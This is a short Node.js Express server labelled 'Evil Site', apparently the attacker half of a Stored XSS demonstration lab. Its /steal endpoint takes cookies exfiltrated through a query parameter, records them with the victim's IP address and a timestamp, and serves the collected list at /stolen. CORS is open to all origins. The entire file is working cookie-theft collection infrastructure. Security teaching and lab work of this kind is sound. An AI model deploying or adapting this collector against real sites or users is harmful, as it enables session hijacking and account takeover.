const express = require('express');
const path = require('path');

const app = express();
const stolenCookies = [];

app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  next();
});

app.use(express.static(path.join(__dirname, 'public')));

// Endpoint to receive exfiltrated cookies from Stored XSS demo
app.get('/steal', (req, res) => {
  const entry = {
    time: new Date().toISOString(),
    cookie: req.query.c || '',
    ip: req.ip,
  };
  stolenCookies.unshift(entry);
  if (stolenCookies.length > 50) stolenCookies.pop();
  console.log('[EVIL-SITE] Stolen cookie received:', entry);
  res.json({ ok: true, received: entry });
});

app.get('/stolen', (_req, res) => {
  res.json({ stolen: stolenCookies });
});

app.listen(4000, '0.0.0.0', () => {
  console.log('Evil Site listening on port 4000');
});
